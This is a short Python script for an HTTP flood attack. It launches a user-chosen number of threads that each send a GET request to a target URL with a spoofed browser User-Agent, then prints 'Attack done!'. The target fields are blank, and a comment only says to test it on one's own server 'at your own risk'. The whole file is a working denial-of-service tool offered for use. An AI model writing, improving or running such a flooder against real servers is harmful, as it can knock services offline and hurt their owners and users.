from socket import *
import requests, random, time
import threading

# test this on your own web server! if someone know is you take YOUR OWN RISK!

ip_target = ""
url = ""

port = 1234

data = getaddrinfo(ip_target, port)
print(f"[INFO]: Target: {data}")

headers = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
}


count = int(input("count: "))

def shoot(i):
    try:
        r = requests.get(url, headers=headers)

        print(f"[{i}] {r.status_code}")
    except Exception as e:
        print(f"[{i}] ERROR: {e}")

threads = []

for i in range(1, count + 1):
    t = threading.Thread(target=shoot, args=(i,))
    t.start()
    threads.append(t)

for t in threads:
    t.join()

print("Attack done!")
